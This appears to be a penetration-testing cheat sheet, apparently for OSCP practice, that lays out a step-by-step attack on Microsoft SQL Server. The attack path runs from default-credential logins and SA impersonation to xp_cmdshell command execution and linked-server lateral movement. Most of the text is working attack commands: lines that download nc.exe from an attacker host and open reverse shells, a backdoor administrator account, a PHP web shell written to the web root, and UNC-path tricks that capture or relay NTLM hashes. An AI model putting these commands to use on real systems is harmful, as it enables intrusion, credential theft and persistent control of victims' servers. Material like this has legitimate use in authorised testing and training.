
## 🗄️ Mssql — Rce & Lateral Movement

> [!ABSTRACT]
> **MSSQL FLOW**
> Authenticate → enumerate roles/impersonation/links → obtain RCE or lateral movement → capture or reuse credentials → verify execution.
>

> [!ABSTRACT]
> **MSSQL ATTACK SURFACE**
> MSSQL may provide initial RCE, linked-server lateral movement, UNC hash capture/relay, and privilege escalation through impersonation.
>
>
> - **Initial RCE** via xp_cmdshell (if SA or sysadmin creds)
> - **Lateral movement** via linked servers
> - **Hash capture** via UNC path injection → crack/relay
> - **Privilege escalation** via impersonation


### [ ] Step 1: Connect to MSSQL

> [!EXAMPLE]
> **Step 1: Connect to MSSQL**
>
```
# From Linux attacker:
mssqlclient.py corp.local/sa@<TARGET_IP> -windows-auth
mssqlclient.py sa@<TARGET_IP>                          # SQL auth (no -windows-auth)
mssqlclient.py corp.local/user:'pass'@<TARGET_IP> -windows-auth

# From Windows:
# sqlcmd:
sqlcmd -S <TARGET_IP> -U sa -P password -Q "SELECT @@version"
# Or PowerUpSQL:
. .\PowerUpSQL.ps1
Get-SQLInstanceDomain | Get-SQLConnectionTestThreaded -Verbose

```


### [ ] Step 2: Enumerate MSSQL

> [!EXAMPLE]
> **Step 2: Enumerate MSSQL**
>
```
-- Version and context:
SELECT @@version;
SELECT SYSTEM_USER;        -- SQL login name
SELECT USER_NAME();        -- DB user
SELECT IS_SRVROLEMEMBER('sysadmin');    -- 1 = yes, sysadmin!

-- Enumerate all databases:
SELECT name FROM master.dbo.sysdatabases;

-- Users and roles:
SELECT name, type_desc FROM master.sys.server_principals;
SELECT IS_SRVROLEMEMBER('sysadmin', name) AS is_sa, name 
FROM master.sys.server_principals WHERE type = 'S';

-- Check impersonation rights (CRITICAL — see section below):
SELECT distinct b.name FROM sys.server_permissions a
INNER JOIN sys.server_principals b ON a.grantor_principal_id = b.principal_id
WHERE a.permission_name = 'IMPERSONATE';

-- Linked servers (CRITICAL — see section below):
SELECT srvname, srvproduct, isremote FROM master..sysservers;
EXEC sp_linkedservers;

```


### [ ] Step 3: Enable xp_cmdshell (if sysadmin)

> [!EXAMPLE]
> **Step 3: Enable xp_cmdshell (if sysadmin)**
>
```
-- Check if xp_cmdshell is enabled:
SELECT value FROM sys.configurations WHERE name = 'xp_cmdshell';

-- Enable it:
EXEC sp_configure 'show advanced options', 1; RECONFIGURE;
EXEC sp_configure 'xp_cmdshell', 1; RECONFIGURE;

-- Execute commands:
EXEC xp_cmdshell 'whoami';
EXEC xp_cmdshell 'net user';
EXEC xp_cmdshell 'ipconfig';

-- One-liner reverse shell (generate b64 with msfvenom or revshells.com):
EXEC xp_cmdshell 'powershell -nop -w hidden -enc <BASE64_PAYLOAD>';

-- Download and execute:
EXEC xp_cmdshell 'powershell -c "Invoke-WebRequest http://<LHOST>/nc.exe -OutFile C:\Windows\Temp\nc.exe"';
EXEC xp_cmdshell 'C:\Windows\Temp\nc.exe <LHOST> 4444 -e cmd';

-- Add admin user:
EXEC xp_cmdshell 'net user hax P@ss123! /add && net localgroup administrators hax /add';

```


### [ ] Step 4: Impersonation Attack (non-sysadmin → sysadmin)

> [!EXAMPLE]
> **Step 4: Impersonation Attack (non-sysadmin → sysadmin)**
>
```
-- You have a low-priv SQL login but IMPERSONATE permission on SA or sysadmin:
-- First check who you can impersonate:
SELECT distinct b.name FROM sys.server_permissions a
INNER JOIN sys.server_principals b ON a.grantor_principal_id = b.principal_id
WHERE a.permission_name = 'IMPERSONATE';

-- Impersonate SA or sysadmin user:
EXECUTE AS LOGIN = 'sa';
SELECT IS_SRVROLEMEMBER('sysadmin');   -- Should return 1 now

-- Now enable xp_cmdshell and get RCE:
EXEC sp_configure 'show advanced options', 1; RECONFIGURE;
EXEC sp_configure 'xp_cmdshell', 1; RECONFIGURE;
EXEC xp_cmdshell 'whoami';

-- Revert back (if needed):
REVERT;

```


### [ ] Step 5: Linked Server Lateral Movement

> This is a KEY OSCP path: MS01 has MSSQL → MS01's MSSQL is linked to MS02's MSSQL → you run commands on MS02

> [!EXAMPLE]
> **Step 5: Linked Server Lateral Movement**
>
```
-- Enumerate linked servers from current MSSQL:
EXEC sp_linkedservers;
SELECT srvname, isremote FROM master..sysservers;

-- Test execution on linked server:
-- Single hop (MS01 → MS02):
SELECT * FROM OPENQUERY("<LINKED_SERVER_NAME>", 'SELECT @@version, @@servername, SYSTEM_USER');
SELECT * FROM OPENQUERY("MS02\SQLEXPRESS", 'SELECT IS_SRVROLEMEMBER(''sysadmin'')');

-- Execute xp_cmdshell on linked server:
EXEC ('xp_cmdshell ''whoami''') AT [MS02\SQLEXPRESS];
-- Or via OPENQUERY:
SELECT * FROM OPENQUERY("MS02\SQLEXPRESS", 'EXEC xp_cmdshell ''whoami''');

-- Enable xp_cmdshell on linked server if not enabled:
EXEC ('sp_configure ''show advanced options'', 1; RECONFIGURE;') AT [MS02\SQLEXPRESS];
EXEC ('sp_configure ''xp_cmdshell'', 1; RECONFIGURE;') AT [MS02\SQLEXPRESS];
EXEC ('xp_cmdshell ''powershell -enc <BASE64_PAYLOAD>''') AT [MS02\SQLEXPRESS];

-- Double hop (MS01 → MS02 → MS03):
EXEC ('EXEC (''xp_cmdshell ''''whoami'''''') AT [MS03]') AT [MS02\SQLEXPRESS];

-- Get reverse shell on MS02 from MS01's MSSQL link:
EXEC ('xp_cmdshell ''powershell -c "Invoke-WebRequest http://<LHOST>/nc.exe -OutFile C:\Windows\Temp\nc.exe; C:\Windows\Temp\nc.exe <LHOST> 5555 -e cmd"''') AT [MS02\SQLEXPRESS];

```


### [ ] Step 6: UNC Path Injection → Hash Capture

> [!EXAMPLE]
> **Step 6: UNC Path Injection → Hash Capture**
>
```
# If you can't run xp_cmdshell but have any SQL access:
# Trigger MSSQL to authenticate to YOUR SMB → capture NetNTLMv2 hash

# Setup Responder on attacker:
sudo responder -I tun0 -wv

# In MSSQL — trigger UNC auth:
EXEC xp_dirtree '\\<LHOST>\share';
EXEC xp_fileexist '\\<LHOST>\share\file';
-- Or via SQLi in web app:
-- '; EXEC xp_dirtree '\\<LHOST>\x'; --

# Capture hash in Responder → crack:
hashcat -m 5600 netntlm.txt /usr/share/wordlists/rockyou.txt

# NTLM Relay instead of cracking (if SMB signing off):
# Setup relay:
sudo python3 ntlmrelayx.py -t smb://<TARGET_IP> -smb2support
# Trigger UNC:
EXEC xp_dirtree '\\<LHOST>\share';
# Get SAM dump or shell on TARGET

```


### [ ] Step 7: Read/Write Files via MSSQL

> [!EXAMPLE]
> **Step 7: Read/Write Files via MSSQL**
>
```
-- Read file (needs BULK INSERT permission):
BULK INSERT ##tempcsv FROM 'C:\Windows\System32\drivers\etc\hosts'
WITH (ROWTERMINATOR = '\n', FIELDTERMINATOR = ',');
SELECT * FROM ##tempcsv;

-- Read file via OPENROWSET:
SELECT * FROM OPENROWSET(BULK N'C:\Windows\System32\drivers\etc\hosts', SINGLE_CLOB) t;
SELECT * FROM OPENROWSET(BULK N'C:\inetpub\wwwroot\web.config', SINGLE_CLOB) t;

-- Write file (if sysadmin + proper permissions):
EXEC xp_cmdshell 'echo ^<?php system($_GET["cmd"]); ?^> > C:\inetpub\wwwroot\cmd.php';

```


### [ ] MSSQL Full Attack Decision Tree
> [!ABSTRACT]
> **TACTICAL ROUTE**
> Use this as the branch point. Check each applicable path before moving on.
>

> [!EXAMPLE]
> **MSSQL Full Attack Decision Tree**
>
```
MSSQL Found (port 1433 or 1434 UDP)
        │
        ▼
Try default/found creds:
    sa : (blank)
    sa : sa
    sa : password
    sa : Password123
    <hostname> : <hostname>
    <domain_user> : <known_pass>
        │
    ┌───┴───┐
    │       │
 Sysadmin? Not sysadmin?
    │       │
    │       ▼
    │   Check IMPERSONATE rights
    │   → Can impersonate SA? → EXECUTE AS LOGIN='sa'
    │   → Now sysadmin!
    │       │
    ▼       ▼
Enable xp_cmdshell → RCE on current server
        │
        ▼
Check linked servers (sp_linkedservers)
        │
    ┌───┴────────────────────────────┐
    │                                │
No links                      Links found
    │                                │
    │                         Execute on linked server
    │                         → xp_cmdshell there
    │                         → Get shell on MS02/DC
    │
    ▼
UNC injection → Responder → crack NetNTLMv2
→ or NTLM relay if SMB signing off


```


---

